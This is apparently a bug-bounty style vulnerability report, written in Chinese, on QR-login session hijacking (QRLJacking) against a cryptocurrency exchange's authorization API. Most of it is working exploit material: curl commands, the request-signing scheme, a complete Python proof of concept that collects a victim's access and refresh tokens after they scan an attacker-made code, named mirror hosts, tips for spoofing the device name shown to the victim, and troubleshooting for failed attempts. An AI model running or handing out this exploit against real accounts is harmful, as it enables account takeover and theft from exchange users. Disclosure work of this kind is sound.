# bitbase 扫码登录 QRLJacking：匿名建码方领取受害者会话 token

## 一、结论

`/uaapi/uaa/authorize/token/*` 的扫码登录流程中，**二维码（qrKey）与创建它的客户端没有任何绑定**：

- 建码接口匿名开放，返回 `qrKey` + 该票据专属的 2048bit RSA 私钥；
- 受害者用自己的 Bearer 调 `qrLogin`（`scanStatus=3`）确认；
- 建码方**不带任何凭据**调 `qrResult`，即拿到受害者的 `accessToken` / `refreshToken`。

签发的 JWT `userId` 等于**确认者**，`device: "unknown"`，换镜像、换 UA 均可继续使用，无设备/IP 绑定 → 跨身份完整账号接管。

同类问题参考（互补，不重复）：MGBX `/uc/p/oauth` 确认页来源字段伪造（仅提示失效，low）；MEXC qrcode `check/binding` 无会话绑定（仅轮询）。本条是**票据归属缺失导致 token 被第三方领走**。

## 二、前置条件

1. 受害者已登录 bitbase App/Web（任意普通用户 Bearer 即可）。
2. 验证者能诱使受害者扫描并确认验证者生成的二维码（QRLJacking 的唯一一次交互）。
3. 验证者自身**零账号、零凭据**，只需匿名网络访问。
4. `www.bitbase.com` 与全部 EdgeOne 镜像（如 `www.nqrtam.com`、`www.cmnrdz.com`）同一后端，可任选；执行机有系统代理时 `curl --noproxy '*'`，python `trust_env=False`。

## 三、签名机制

```
canonical = "timestamp=<毫秒时间戳>&qrKey=<qrKey>"
sign      = base64( SHA1withRSA(privateKey, canonical) )
```

- `privateKey`：建码接口 `/qr` 返回的 RSA 私钥（PKCS#1 DER 的 base64）。
- 每个请求现打新 `timestamp`，不要复用。

## 四、复现步骤

### 步骤 1：匿名建码（无 Authorization）

```bash
curl -sS --noproxy '*' 'https://<H>/uaapi/uaa/authorize/token/qr' \
  -H 'Accept: application/json' \
  -H 'client-device-name: ATTACKER-VPS-QR'
```

```json
{"code":200,"data":{"qrKey":"<32hex>","privateKey":"MIICdgIBADANBgkqhkiG9w0BAQEFAASCAmAwggJcAgEAAoGB..."}}
```

`qrKey`：32 hex；`privateKey`：2048bit，用于后续所有签名。`client-device-name` 稍后会原样出现在受害者确认弹窗里（见步骤 2）。

### 步骤 2：受害者确认（阳性对照可用自建账号 B 的 Bearer）

预览（`scanStatus=1`）：

```bash
TS=$(date +%s%3N)
SIGN=$(python3 -c '...')   # base64(SHA1withRSA("timestamp='$TS'&qrKey=<qrKey>"))
curl -sS --noproxy '*' "https://<H>/uaapi/uaa/authorize/token/qrLogin?qrKey=<qrKey>&sign=$SIGN&scanStatus=1&timestamp=$TS" \
  -H 'Authorization: Bearer <B accessToken>'
```

```json
{"code":200,"data":{"clientIp":"176.106.33.135","clientIpAddr":"Kędzierzyn-Koźle","clientDeviceName":"ATTACKER-VPS-QR"}}
```

判据：`clientDeviceName` == 建码时的 `client-device-name`（确认页的设备名/IP 由建码方自报，可伪造，唯一反 QRLJacking 提示不可信）。

确认（`scanStatus=3`，新 timestamp 新 sign）：

```json
{"code":200,"msg":"Success.","data":null}
```

服务端不校验该登录用户与被扫码票据的来源关系。

### 步骤 3：匿名领取 token（完全不带 Authorization）

```bash
TS=$(date +%s%3N); SIGN=...
curl -sS --noproxy '*' "https://<H>/uaapi/uaa/authorize/token/qrResult?qrKey=<qrKey>&sign=$SIGN&timestamp=$TS"
```

```json
{"code":200,"data":{"loginStatus":1,"accessToken":"eyJhbGci...","refreshToken":"eyJhbGci..."}}
```

JWT payload：

```json
{"sub":"<REDACTED>","userId":2360507569,"accountId":"2360507569","scope":"auth","device":"unknown"}
```

`userId` = 确认者，不是建码方。

### 步骤 4：使用劫持到的 token（换镜像 + 换 UA）

```bash
curl -sS --noproxy '*' 'https://<另一镜像>/uaapi/user/user/getDesensitizedUserInfo' \
  -H 'User-Agent: curl/8.5.0' -H 'Authorization: Bearer <步骤3 accessToken>'
# 200 {"code":200,"data":{"userId":2360507569,"email":"qb***<REDACTED>",...}}

curl -sS --noproxy '*' 'https://<另一镜像>/fapi/user/v2/balance/bills' \
  -H 'User-Agent: curl/8.5.0' -H 'Authorization: Bearer <同上>'
# 200 {"returnCode":0,"msgInfo":"success","error":null,"result":{"page":1,"ps":10,"total":0,"items":[]}}
```

### 步骤 5（附带）：qrKey 私钥对全体登录用户开放

```bash
curl -sS --noproxy '*' 'https://<H>/uaapi/uaa/authorize/token/qrKey?qrKey=<qrKey>' \
  -H 'Authorization: Bearer <任意已登录用户 Bearer>'
# 200 data.privateKey 与建码返回逐字节相同
```

任何登录用户都能取到任意二维码的私钥 → 可代替建码方重签该票据。

## 五、最小 Python PoC

```python
import base64, time
import requests
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

HOST = "https://<mirror>"
UA   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"
VICTIM_TOKEN = "<确认者 Bearer，阳性对照用自建账号 B>"

s = requests.Session()
s.trust_env = False

# 1) 匿名建码
r = s.get(f"{HOST}/uaapi/uaa/authorize/token/qr",
          headers={"Accept": "application/json",
                   "client-device-name": "ATTACKER-VPS-QR",
                   "User-Agent": UA}, timeout=20)
d = r.json()["data"]
qr_key, priv_b64 = d["qrKey"], d["privateKey"]
print("[1] qrKey:", qr_key)

key = serialization.load_der_private_key(base64.b64decode(priv_b64), password=None)

def sign():
    ts = int(time.time() * 1000)
    msg = f"timestamp={ts}&qrKey={qr_key}".encode()
    sig = base64.b64encode(key.sign(msg, padding.PKCS1v15(), hashes.SHA1())).decode()
    return ts, sig

def qr_login(status, token):
    ts, sig = sign()
    return s.get(f"{HOST}/uaapi/uaa/authorize/token/qrLogin",
                 params={"qrKey": qr_key, "sign": sig,
                         "scanStatus": status, "timestamp": ts},
                 headers={"Authorization": f"Bearer {token}", "User-Agent": UA},
                 timeout=20).json()

# 2) 预览 + 确认（受害者侧）
print("[2] preview :", qr_login(1, VICTIM_TOKEN))
print("[2] confirm :", qr_login(3, VICTIM_TOKEN))

# 3) 匿名领取
ts, sig = sign()
r = s.get(f"{HOST}/uaapi/uaa/authorize/token/qrResult",
          params={"qrKey": qr_key, "sign": sig, "timestamp": ts},
          headers={"User-Agent": UA}, timeout=20)
tok = r.json()["data"]["accessToken"]
print("[3] stolen accessToken:", tok[:32] + "...")

# 4) 换 UA 使用
print("[4] whoami:", s.get(f"{HOST}/uaapi/user/user/getDesensitizedUserInfo",
                           headers={"Authorization": f"Bearer {tok}",
                                    "User-Agent": "curl/8.5.0"}, timeout=20).json())
```

## 六、判据汇总

| # | 判据 | 期望 |
|---|---|---|
| 1 | `qrResult` 不带 Authorization | 200 + `loginStatus=1` + accessToken/refreshToken |
| 2 | 解 JWT | `userId` == 确认者账号，`device=unknown` |
| 3 | 换 Host / 换 UA 用该 token | `getDesensitizedUserInfo` 返回同一 userId |
| 4 | 同 qrKey 再次 `qrResult` | `{"code":921,"msg":"二维码已过期"}`（一次性） |
| 5 | 任意登录 Bearer 调 `/token/qrKey` | 返回建码时的同一私钥 |

## 七、失败时的常见原因

1. **签名不对**：必须是 `timestamp=..&qrKey=..` 顺序拼接 + **SHA1withRSA** + base64；用 SHA256/HMAC 一律 40x。
2. **timestamp 复用/过期**：每步现打毫秒时间戳；连续复用会验签失败。
3. **qrResult 被重复调用**：票据一次性，第二次必 `921`，需重新建码重新确认。
4. **并发抢票只成一方**：两线程同时轮询同一已确认 qrKey，仅一方 200，另一方 921 —— 这是预期的，不是缺陷不成立。
5. **确认方 Bearer 无效/过期** → `qrLogin` 401；用刚登录得到的 accessToken。
6. **走代理/CDN 回包被改写**：`--noproxy '*'` 直连源站 IP 并保留 `Host:`，或与镜像响应逐字节比对。
7. **确认页设备名不对**：设备名取自建码请求的 `client-device-name` 头（不是 UA、不是 query），要改这个头。

## 八、影响与定级

- 效果：一次扫码确认 = 完整账号接管（读取脱敏资料、余额账单/提币地址等 `/fapi` 私有接口，refreshToken 可续期）。
- 反制提示失效：确认弹窗展示的 IP/地区/设备名由建码方 `client-device-name` 与出口 IP 自报，攻击者可伪装成「用户本人同一台设备」。
- 定级 **high**：非零交互（需受害者扫码确认），但服务端缺票据归属校验 + token 无设备绑定，利用面为跨身份接管。